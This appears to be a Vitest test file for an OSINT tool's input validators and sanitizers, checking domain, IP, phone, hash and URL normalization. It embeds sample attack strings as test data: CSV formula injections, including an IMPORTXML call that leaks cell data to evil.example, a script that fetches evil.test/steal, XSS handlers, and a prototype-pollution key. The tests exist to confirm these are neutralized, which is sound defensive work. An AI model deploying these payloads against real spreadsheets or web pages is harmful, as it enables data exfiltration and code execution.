import { describe, expect, it } from "vitest";
import {
  validateAndNormalizeDomain,
  validateAndNormalizeEmail,
  validateAndNormalizeIp,
  validateAndNormalizeUrl,
  validateAndNormalizeHash,
  validateAndNormalizePhone,
  validateAndNormalizeUsername,
  detectTargetType,
  canonicalizeTarget,
  TargetValidationError,
} from "@/lib/providers/validators";
import { sanitizeCsvCell, serializeSafeCsv } from "@/lib/security/csv-safe";
import {
  sanitizeUntrustedText,
  sanitizeAttributeValue,
  canonicalizeUrlForDedup,
  sanitizeExternalHref,
} from "@/lib/security/sanitize";
import { localIdentityProvider } from "@/lib/providers/adapters/local-identity";

describe("Target Validators & Canonicalization", () => {
  it("normalizes standard and IDN domains and rejects invalid or internal TLDs", () => {
    const std = validateAndNormalizeDomain("  ExAmPlE.CoM. ");
    expect(std.asciiDomain).toBe("example.com");
    expect(std.tld).toBe("com");
    expect(std.isIdn).toBe(false);

    const idn = validateAndNormalizeDomain("münchen.de");
    expect(idn.asciiDomain).toBe("xn--mnchen-3ya.de");
    expect(idn.isIdn).toBe(true);

    expect(() => validateAndNormalizeDomain("not a domain")).toThrow(TargetValidationError);
    expect(() => validateAndNormalizeDomain("1.1.1.1")).toThrow(TargetValidationError);
    expect(() => validateAndNormalizeDomain("vault.internal")).toThrow(/reserved\/internal/i);
    expect(() => validateAndNormalizeDomain("app.localhost")).toThrow(/reserved\/internal/i);
  });

  it("validates IPv4 & IPv6 and blocks private/reserved/metadata IPs from external OSINT lookup", () => {
    const v4 = validateAndNormalizeIp("1.1.1.1");
    expect(v4.version).toBe(4);
    expect(v4.isPublic).toBe(true);

    const v6 = validateAndNormalizeIp("2606:4700:4700::1111");
    expect(v6.version).toBe(6);
    expect(v6.isPublic).toBe(true);

    expect(validateAndNormalizeIp("127.0.0.1").isPublic).toBe(false);
    expect(validateAndNormalizeIp("10.0.0.5").isPublic).toBe(false);
    expect(validateAndNormalizeIp("169.254.169.254").isPublic).toBe(false);
    expect(validateAndNormalizeIp("::1").isPublic).toBe(false);

    expect(() => canonicalizeTarget("ip", "169.254.169.254")).toThrow(/blocked/i);
    expect(() => canonicalizeTarget("ip", "192.168.1.1")).toThrow(/blocked/i);
    expect(() => validateAndNormalizeIp("999.999.999.999")).toThrow(TargetValidationError);
  });

  it("validates RFC 5322 email addresses and detects disposable email providers locally", async () => {
    const valid = validateAndNormalizeEmail("Analyst.Team+tag@Example.ORG");
    expect(valid.normalizedEmail).toBe("analyst.team+tag@example.org");
    expect(valid.domain).toBe("example.org");

    expect(() => validateAndNormalizeEmail("invalid..dots@example.com")).toThrow(TargetValidationError);
    expect(() => validateAndNormalizeEmail("@example.com")).toThrow(TargetValidationError);

    const dispRes = await localIdentityProvider.execute("temp@mailinator.com", {
      investigationId: "00000000-0000-0000-0000-000000000001",
      workspaceId: "00000000-0000-0000-0000-000000000002",
      userId: "00000000-0000-0000-0000-000000000003",
      targetType: "email",
      rawInput: "temp@mailinator.com",
      canonicalTarget: "temp@mailinator.com",
      scopePurpose: "Unit test disposable check",
      externalConsentGranted: false,
    });
    expect(dispRes.status).toBe("completed");
    const dispFinding = dispRes.findings.find((f) => f.featureCode === "ID-03");
    expect(dispFinding?.attributes.isDisposable).toBe(true);
  });

  it("accepts Bangladeshi mobile numbers in the formats people write them", () => {
    for (const input of [
      "01712345678",
      "01712-345678",
      " 017 1234 5678 ",
      "(017) 12345678",
      "8801712345678",
      "880 1712-345678",
      "008801712345678",
      "+8801712345678",
      "+880 1712-345678",
    ]) {
      const phone = validateAndNormalizePhone(input);
      expect([input, phone.e164, phone.countryCode, phone.isValid]).toEqual([input, "+8801712345678", "BD", true]);
      if (!input.startsWith("(")) expect([input, detectTargetType(input)]).toEqual([input, "phone"]);
    }
    for (const operator of ["013", "014", "015", "016", "017", "018", "019"]) {
      expect(validateAndNormalizePhone(`${operator}12345678`).isValid).toBe(true);
    }
  });

  it("does not guess a country for other local numbers or mistake other input for a phone number", () => {
    for (const input of ["0171234567", "017123456789", "01112345678", "0212345678", "2025550123", "8800212345678"]) {
      expect(() => validateAndNormalizePhone(input)).toThrow(TargetValidationError);
      expect([input, detectTargetType(input)]).not.toEqual([input, "phone"]);
    }
    expect(detectTargetType("user01712345678")).toBe("username");
    expect(detectTargetType("a".repeat(21) + "01712345678")).toBe("hash");
    // An explicit country still wins
    expect(validateAndNormalizePhone("01712345678", "GB").countryCode).not.toBe("BD");
    expect(validateAndNormalizePhone("+441712345678").e164).toBe("+441712345678");
  });

  it("validates ITU-T E.164 phone numbers and extracts numbering plan metadata without subscriber lookup", async () => {
    const phone = validateAndNormalizePhone("+1 415 555 2671");
    expect(phone.e164).toBe("+14155552671");
    expect(phone.countryCode).toBe("US");
    expect(phone.callingCode).toBe("+1");

    expect(() => validateAndNormalizePhone("123")).toThrow(TargetValidationError);

    const res = await localIdentityProvider.execute("+442079460958", {
      investigationId: "00000000-0000-0000-0000-000000000001",
      workspaceId: "00000000-0000-0000-0000-000000000002",
      userId: "00000000-0000-0000-0000-000000000003",
      targetType: "phone",
      rawInput: "+442079460958",
      canonicalTarget: "+442079460958",
      scopePurpose: "Unit test ITU phone numbering check",
      externalConsentGranted: false,
    });
    expect(res.findings.some((f) => f.featureCode === "ID-07")).toBe(true);
    expect(res.findings.some((f) => f.featureCode === "ID-08")).toBe(true);
  });

  it("validates cryptographic file hashes (MD5, SHA-1, SHA-256, SHA-512) and rejects malformed digests", () => {
    expect(validateAndNormalizeHash("d41d8cd98f00b204e9800998ecf8427e").algorithm).toBe("md5");
    expect(validateAndNormalizeHash("da39a3ee5e6b4b0d3255bfef95601890afd80709").algorithm).toBe("sha1");
    expect(
      validateAndNormalizeHash(
        "E3B0C44298FC1C149AFBF4C8996FB92427AE41E4649B934CA495991B7852B855"
      )
    ).toEqual({
      normalizedHash: "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
      algorithm: "sha256",
    });

    expect(() => validateAndNormalizeHash("zzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzz")).toThrow(TargetValidationError);
    expect(() => validateAndNormalizeHash("abcdef1234")).toThrow(TargetValidationError);
  });

  it("validates URLs, usernames, and auto-detects target types accurately", () => {
    expect(validateAndNormalizeUrl("https://Example.com/path?a=1").hostname).toBe("example.com");
    expect(() => validateAndNormalizeUrl("javascript:alert(1)")).toThrow(TargetValidationError);
    expect(() => validateAndNormalizeUrl("https://user:secret@example.com")).toThrow(TargetValidationError);

    expect(validateAndNormalizeUsername("@octocat")).toBe("octocat");
    expect(() => validateAndNormalizeUsername("../admin")).toThrow(TargetValidationError);

    expect(detectTargetType("https://cloudflare.com")).toBe("url");
    expect(detectTargetType("security@cloudflare.com")).toBe("email");
    expect(detectTargetType("1.1.1.1")).toBe("ip");
    expect(detectTargetType("e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855")).toBe("hash");
    expect(detectTargetType("+14155552671")).toBe("phone");
    expect(detectTargetType("cloudflare.com")).toBe("domain");
    expect(detectTargetType("Cloudflare Inc")).toBe("organization");
    expect(detectTargetType("torvalds")).toBe("username");
  });
});

describe("Spreadsheet Formula-Injection Defense & Untrusted Content Sanitizer", () => {
  it("neutralizes Excel/Calc/Sheets formula injection triggers in CSV cells", () => {
    expect(sanitizeCsvCell("=CMD|' /C calc'!A0")).toBe(`"'=CMD|' /C calc'!A0"`);
    expect(sanitizeCsvCell("+SUM(A1:A10)")).toBe(`"'+SUM(A1:A10)"`);
    expect(sanitizeCsvCell("-2+3+cmd")).toBe(`"'-2+3+cmd"`);
    expect(sanitizeCsvCell("@SUM(1+1)")).toBe(`"'@SUM(1+1)"`);
    expect(sanitizeCsvCell("   =HYPERLINK(\"http://evil.test\")")).toMatch(/^"'   =HYPERLINK/);

    const csv = serializeSafeCsv(
      ["Indicator", "Summary"],
      [["example.com", '=IMPORTXML(CONCAT("http://evil.example/",A1),"//a")']]
    );
    expect(csv).toContain(`"'=IMPORTXML`);
  });

  it("strips tags exactly like the patterns it replaced, but in linear time", () => {
    const previous = (text: string) =>
      text
        .replace(/<script[\s\S]*?>[\s\S]*?<\/script>/gi, "")
        .replace(/<style[\s\S]*?>[\s\S]*?<\/style>/gi, "")
        .replace(/<[^>]+>/g, "")
        .trim();
    // Random mixes of the pieces that matter, from a fixed seed
    const pieces = ["<", ">", "<script", "</script>", "<SCRIPT>", "<style>", "</Style>", "a", " ", "İ", "/", "<b>", "\n"];
    let seed = 42;
    const next = () => (seed = (seed * 1103515245 + 12345) % 2147483648);
    for (let i = 0; i < 20_000; i++) {
      const text = Array.from({ length: next() % 14 }, () => pieces[next() % pieces.length]).join("");
      expect(sanitizeUntrustedText(text)).toBe(previous(text));
    }

    const started = performance.now();
    for (const piece of ["<", "<script", "<script>", "<style", "<>"]) {
      sanitizeUntrustedText(piece.repeat(1_000_000 / piece.length));
    }
    expect(performance.now() - started).toBeLessThan(2_000);
  });

  it("strips active HTML/script payloads, blocks prototype pollution keys, and canonicalizes URLs", () => {
    const dirty = `Server Banner <script>fetch('https://evil.test/steal')</script><img src=x onerror="alert(1)"> Nginx`;
    const clean = sanitizeUntrustedText(dirty);
    expect(clean).not.toContain("<script");
    expect(clean).not.toContain("onerror");
    expect(clean).toBe("Server Banner  Nginx");

    const rawObj = JSON.parse('{"safe":"<b>ok</b>","__proto__":{"polluted":true}}');
    const cleanAttr = sanitizeAttributeValue(rawObj) as Record<string, unknown>;
    expect(cleanAttr.safe).toBe("ok");
    expect(Object.prototype.hasOwnProperty.call(cleanAttr, "__proto__")).toBe(false);

    expect(
      canonicalizeUrlForDedup("https://Example.com/research/?utm_source=twitter&b=2&a=1#frag")
    ).toBe("https://example.com/research/?a=1&b=2");

    expect(sanitizeExternalHref("javascript:alert(1)")).toBeNull();
    expect(sanitizeExternalHref("data:text/html,<script>alert(1)</script>")).toBeNull();
    expect(sanitizeExternalHref("https://crt.sh/?q=example.com")).toBe("https://crt.sh/?q=example.com");
  });
});
